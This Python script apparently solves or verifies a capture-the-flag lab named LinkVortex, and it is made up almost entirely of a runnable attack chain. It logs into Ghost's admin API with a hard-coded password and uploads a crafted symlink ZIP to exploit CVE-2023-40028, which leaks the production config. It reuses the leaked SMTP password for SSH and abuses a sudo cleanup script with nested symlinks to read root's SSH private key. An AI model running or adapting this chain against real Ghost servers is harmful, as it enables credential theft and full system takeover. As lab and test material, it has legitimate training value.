#!/usr/bin/env python3
from __future__ import annotations

import io
import json
import os
import secrets
import stat
import time
import zipfile
from pathlib import Path

import paramiko
import requests

ROOT = Path(__file__).resolve().parents[3]
MANIFEST = json.loads((ROOT / "labs/linkvortex/flags/releases/0.1.0.json").read_text(encoding="utf-8"))
EXPECTED_USER = MANIFEST["flags"]["user"]
EXPECTED_ROOT = MANIFEST["flags"]["root"]

BASE = os.environ.get("LINKVORTEX_BASE_URL", "http://127.0.0.1:18080").rstrip("/")
HOST = "linkvortex.ttp"
ORIGIN = f"http://{HOST}"
ADMIN_EMAIL = "admin@linkvortex.ttp"
ADMIN_PASSWORD = "OctopiFociPilfer45"
SSH_PORT = int(os.environ.get("LINKVORTEX_SSH_PORT", "12222"))


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)
    print("PASS: " + message, flush=True)


def ssh_exec(client: paramiko.SSHClient, command: str) -> tuple[str, str, int]:
    _stdin, stdout, stderr = client.exec_command(command, timeout=30)
    output = stdout.read().decode("utf-8", errors="replace")
    error = stderr.read().decode("utf-8", errors="replace")
    return output, error, stdout.channel.recv_exit_status()


def connect_ssh(username: str, *, password: str | None = None, pkey=None) -> paramiko.SSHClient:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    options = {
        "hostname": "127.0.0.1",
        "port": SSH_PORT,
        "username": username,
        "allow_agent": False,
        "look_for_keys": False,
        "timeout": 20,
        "auth_timeout": 20,
        "banner_timeout": 20,
    }
    if password is not None:
        options["password"] = password
    if pkey is not None:
        options["pkey"] = pkey
    client.connect(**options)
    return client


def read_ghost_config_via_cve() -> dict:
    session = requests.Session()
    headers = {
        "Accept-Version": "v3.0",
        "Host": HOST,
        "Origin": ORIGIN,
        "Referer": ORIGIN + "/ghost/",
    }
    login = session.post(
        BASE + "/ghost/api/v3/admin/session/",
        headers={**headers, "Content-Type": "application/json"},
        json={
            "grant_type": "password",
            "username": ADMIN_EMAIL,
            "password": ADMIN_PASSWORD,
        },
        timeout=25,
    )
    check(login.status_code in (200, 201), "Ghost 5.58.0 Admin API accepts the recovered owner credential")
    check(any(cookie.name == "ghost-admin-api-session" for cookie in session.cookies), "Ghost issues an authenticated Admin API session cookie")

    filename = "ttp-" + secrets.token_hex(8) + ".png"
    archive = io.BytesIO()
    with zipfile.ZipFile(archive, "w", compression=zipfile.ZIP_DEFLATED) as payload:
        entry = zipfile.ZipInfo("content/images/" + filename)
        entry.create_system = 3
        entry.external_attr = (stat.S_IFLNK | 0o777) << 16
        payload.writestr(entry, "/var/lib/ghost/config.production.json")
    archive.seek(0)

    imported = session.post(
        BASE + "/ghost/api/v3/admin/db/",
        headers={
            **headers,
            "Accept": "text/plain, */*; q=0.01",
            "X-Ghost-Version": "5.58",
            "App-Pragma": "no-cache",
            "X-Requested-With": "XMLHttpRequest",
        },
        files={"importfile": ("linkvortex-import.zip", archive, "application/zip")},
        timeout=60,
    )
    check(imported.status_code in (200, 201, 202), "the real Ghost database-import endpoint accepts the crafted ZIP archive")
    try:
        import_result = imported.json()
    except ValueError:
        import_result = {}
    check(not import_result.get("problems"), "Ghost reports no archive-import problems")

    config = None
    last_status = None
    for _ in range(30):
        response = session.get(
            BASE + "/content/images/" + filename,
            headers={"Host": HOST},
            timeout=15,
        )
        last_status = response.status_code
        if response.status_code == 200:
            try:
                candidate = response.json()
            except ValueError:
                candidate = None
            if isinstance(candidate, dict) and candidate.get("mail", {}).get("options", {}).get("auth"):
                config = candidate
                break
        time.sleep(1)
    check(config is not None, f"CVE-2023-40028 reads the live Ghost production configuration (last HTTP {last_status})")
    session.close()
    return config


def main() -> None:
    config = read_ghost_config_via_cve()
    mail_auth = config["mail"]["options"]["auth"]
    check(mail_auth["user"] == "bob@linkvortex.ttp", "the disclosed production configuration identifies Bob's SMTP account")
    bob_password = mail_auth["pass"]
    check(bool(bob_password), "the disclosed SMTP password is present")

    bob = connect_ssh("bob", password=bob_password)
    try:
        user_flag, _error, status = ssh_exec(bob, "cat /home/bob/user.txt")
        check(status == 0 and user_flag.strip() == EXPECTED_USER, "the recovered SMTP credential logs into Bob SSH and retrieves the exact User Flag")

        sudo_list, _error, status = ssh_exec(bob, "sudo -n -l")
        check(status == 0 and "/opt/ghost/clean_symlink.sh" in sudo_list and "*.png" in sudo_list, "Bob has the original narrowly scoped cleanup-script sudo permission")

        sysctl_value, _error, status = ssh_exec(bob, "sysctl -n fs.protected_symlinks")
        check(status == 0 and sysctl_value.strip() == "1", "Ubuntu protected-symlink hardening is enabled")

        suffix = secrets.token_hex(6)
        inner = f"/home/bob/.cache/linkvortex-inner-{suffix}"
        outer = f"/home/bob/.cache/linkvortex-{suffix}.png"
        quarantine = f"/var/quarantined/linkvortex-{suffix}.png"
        try:
            setup, error, status = ssh_exec(
                bob,
                f"ln -sfn /root/.ssh/id_rsa {inner} && "
                f"ln -sfn {inner} {outer} && "
                f"readlink {outer}",
            )
            check(status == 0 and inner in setup, "Bob creates the original double-symlink layout inside the protected home cache")

            disclosure, error, status = ssh_exec(
                bob,
                f"CHECK_CONTENT=true sudo -n /usr/bin/bash /opt/ghost/clean_symlink.sh {outer}",
            )
            check(status == 0, "the original sudo cleanup script accepts the outer symlink without changing its implementation")
            begin = disclosure.find("-----BEGIN OPENSSH PRIVATE KEY-----")
            end_marker = "-----END OPENSSH PRIVATE KEY-----"
            end = disclosure.find(end_marker, begin)
            check(begin >= 0 and end >= 0, "the cleanup script follows the nested link and discloses the root SSH private key")
            private_key = disclosure[begin:end + len(end_marker)] + "\n"
        finally:
            ssh_exec(bob, f"rm -f {inner} {outer}")

    finally:
        bob.close()

    root_key = paramiko.RSAKey.from_private_key(io.StringIO(private_key))
    root = connect_ssh("root", pkey=root_key)
    try:
        root_flag, _error, status = ssh_exec(root, "cat /root/root.txt")
        check(status == 0 and root_flag.strip() == EXPECTED_ROOT, "the recovered root SSH key authenticates as root and retrieves the exact Root Flag")
        ssh_exec(root, f"rm -f {quarantine}")
    finally:
        root.close()

    print("LINKVORTEX COMPLETE GHOST CVE -> BOB SSH -> ROOT SSH PLAYER CHAIN PASSED", flush=True)


if __name__ == "__main__":
    main()
